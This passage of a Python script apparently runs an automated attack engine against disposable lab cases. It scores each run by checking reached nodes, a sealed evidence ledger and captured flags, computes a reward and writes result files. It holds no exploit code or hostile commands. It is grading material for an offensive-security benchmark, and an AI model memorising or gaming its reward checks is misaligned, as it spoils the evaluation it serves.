    data = parse_engine_json(result.stdout)
    if not isinstance(data, dict):
        raise LabError("deepdive run JSON is not an object")
    ledger_path = resolve_ledger(data, state_dir, started_wall)
    ledger_file = resolve_ledger_file(ledger_path)
    ledger_ok = False
    ledger_detail = "no ledger produced"
    seal_ok = False
    seal_mode = "none"
    seal_detail = "no ledger produced"
    seal_verified = False
    seal_verify_detail = "not attempted"
    seal_path = state_dir / "seal.json"

    if ledger_file is not None:
        ledger_ok, ledger_detail = ledger_verify(ledger_file)
        seal_ok, seal_mode, seal_detail = seal_ledger(ledger_path, ledger_file, seal_path)
        if seal_ok:
            seal_verified, seal_verify_detail = seal_verify(seal_path, ledger_file)

    # Nodes come from the engine report plus the verified ledger and
    # content-addressed evidence, not from the engine's stdout claim. The
    # explicit stdout claim is still required, so a report-only fabrication
    # cannot stand in for the engine's own verdict.
    derived, node_evidence = derive_nodes(
        state_dir,
        ledger_file,
        ledger_ok,
        data.get("engagement", ""),
    )
    nodes = cross_check_nodes(normalize_nodes(data), derived)
    node_evidence = {
        name: values if nodes[name] else [] for name, values in node_evidence.items()
    }
    expected = case["expect"]
    missing = [name for name in expected if not nodes.get(name)]
    reward = compute_reward(nodes, expected)

    observed_flag = observed.get("flag") if isinstance(observed, dict) else None
    flag_digest = (
        verify_flag(state_dir, ledger_file, observed_flag, ledger_ok)
        if observed_flag
        else None
    )
    if observed_flag and flag_digest is None:
        log("FAIL: the observed flag is not backed by flag-pivot evidence")

    raw_duration = data.get("duration_seconds", data.get("duration"))
    duration = (
        round(float(raw_duration), 1)
        if isinstance(raw_duration, (int, float))
        else round(elapsed, 1)
    )

    result_doc = {
        "schema": 1,
        "case": case["id"],
        "vector": case["vector"],
        "nodes": nodes,
        "node_evidence": node_evidence,
        "reward": reward,
        "actions": extract_actions(data, ledger_file),
        "ledger": rel(ledger_file),
        "seal": rel(seal_path) if seal_ok else None,
        "duration_seconds": duration,
        "stop_reason": extract_stop_reason(data),
        "ledger_verified": ledger_ok,
        "seal_verified": seal_verified,
        "observed": observed,
        "flag_evidence": flag_digest,
    }
    templates = (
        data.get("templates")
        or data.get("templates_used")
        or data.get("validated_templates")
    )
    if isinstance(templates, list):
        result_doc["templates"] = templates

    RESULTS.mkdir(parents=True, exist_ok=True)
    result_file = RESULTS / f"{case['id']}.json"
    result_file.write_text(json.dumps(result_doc, indent=2) + "\n", encoding="utf-8")

    reached = ",".join(name for name in EXPECTED_NODES if nodes.get(name)) or "none"
    log(
        f"case {case['id']}: reward {reward:.4f}  nodes {reached}  "
        f"actions {result_doc['actions']}  stop {result_doc['stop_reason']}"
    )
    log(
        f"  ledger {rel(ledger_file) or 'missing'} verify={'ok' if ledger_ok else 'FAIL'}"
        + (f" ({ledger_detail[-300:]})" if not ledger_ok else "")
    )
    log(
        f"  seal   {rel(seal_path) if seal_ok else 'missing'} "
        f"mode={seal_mode} verify={'ok' if seal_verified else 'FAIL'}"
        + (f" ({seal_detail[-300:]})" if not seal_ok else "")
    )

    code = 0
    if missing:
        explain_failed_steps(state_dir)
        log("FAIL: expected node not reached: " + ", ".join(missing))
        code = 1
    if not ledger_ok:
        log("FAIL: ledger verify did not pass")
        code = 1
    if not seal_ok:
        log("FAIL: seal did not pass")
        code = 1
    if seal_ok and not seal_verified:
        log("FAIL: seal verify did not pass: " + seal_verify_detail[-300:])
        code = 1
    if observed_flag and flag_digest is None:
        code = 1
    return result_doc, code


def run_all():
    cases = load_cases()
    available, reason = engine_available()
    if not available:
        log("ENGINE NOT READY: bin/medjed deepdive is not available in this build.")
        log(f"  reason: {reason}")
        log("  no lab was started; up/down still work.")
        return {"engine_ready": False, "reason": reason, "cases": []}, 2

    results = []
    code = 0
    for index, case in enumerate(cases):
        log(f"=== case {index + 1}/{len(cases)}: {case['id']} ===")
        try:
            result_doc, case_code = run_case(case)
        except LabError as exc:
            log(f"ERROR: {case['id']}: {exc}")
            results.append({"case": case["id"], "error": str(exc)})
            code = 1
            # A failure before save_state would otherwise leave unnamed
            # containers on the fixed subnets and break the next case.
            try:
                down(case["id"])
            except LabError as cleanup_exc:
                log(f"WARNING: cleanup of {case['id']} failed: {cleanup_exc}")
            continue
        results.append(result_doc)
        code = max(code, case_code)

    if cases:
        last = cases[-1]["id"]
        try:
            down(last)
        except LabError as exc:
            log(f"WARNING: teardown of {last} failed: {exc}")
    return {"engine_ready": True, "cases": results}, code


# ---------------------------------------------------------------------------
# CLI


def list_cases(as_json):
    cases = load_cases()
    if as_json:
        print(json.dumps(cases, indent=2))
        return 0
    print(f"{'case':<12} {'vector':<10} {'target':<16} expect")
    for case in cases:
        compose_file = case_compose(case["id"], case)
        marker = "" if compose_file.is_file() else "  (missing compose; run generate.py)"
        print(
            f"{case['id']:<12} {case['vector']:<10} {case['target']:<16} "
            f"{','.join(case['expect'])}{marker}"
        )
    return 0


def main(argv=None):
    global QUIET_STDOUT
    parser = argparse.ArgumentParser(
        description="Run the medjed deep-dive lab cases (disposable, LAB ONLY)."
    )
    sub = parser.add_subparsers(dest="command", required=True)

    p_list = sub.add_parser("list", help="list cases")
    p_list.add_argument("--json", action="store_true")

    p_up = sub.add_parser("up", help="start a case and verify the topology")
    p_up.add_argument("--case", required=True)

    p_down = sub.add_parser("down", help="tear down a case and its host guard")
    p_down.add_argument("--case", required=True)

    p_run = sub.add_parser("run", help="run the deep-dive engine against a case")
    target = p_run.add_mutually_exclusive_group(required=True)
    target.add_argument("--case")
    target.add_argument("--all", action="store_true")
    p_run.add_argument("--json", action="store_true")

    args = parser.parse_args(argv)
    QUIET_STDOUT = bool(getattr(args, "json", False))

    try:
        if args.command == "list":
            return list_cases(args.json)
        if args.command == "up":
            with run_lock():
                up(case_by_id(load_cases(), args.case))
            return 0
        if args.command == "down":
            with run_lock():
                return down(args.case)
        if args.command == "run":
            with run_lock():
                if args.all:
                    payload, code = run_all()
                else:
                    payload, code = run_case(case_by_id(load_cases(), args.case))
            if args.json:
                print(json.dumps(payload, indent=2))
            return code
    except LabError as exc:
        print(f"ERROR: {exc}", file=sys.stderr)
        return 1
    except KeyboardInterrupt:
        print("interrupted", file=sys.stderr)
        return 130
    return 2


if __name__ == "__main__":
    raise SystemExit(main())
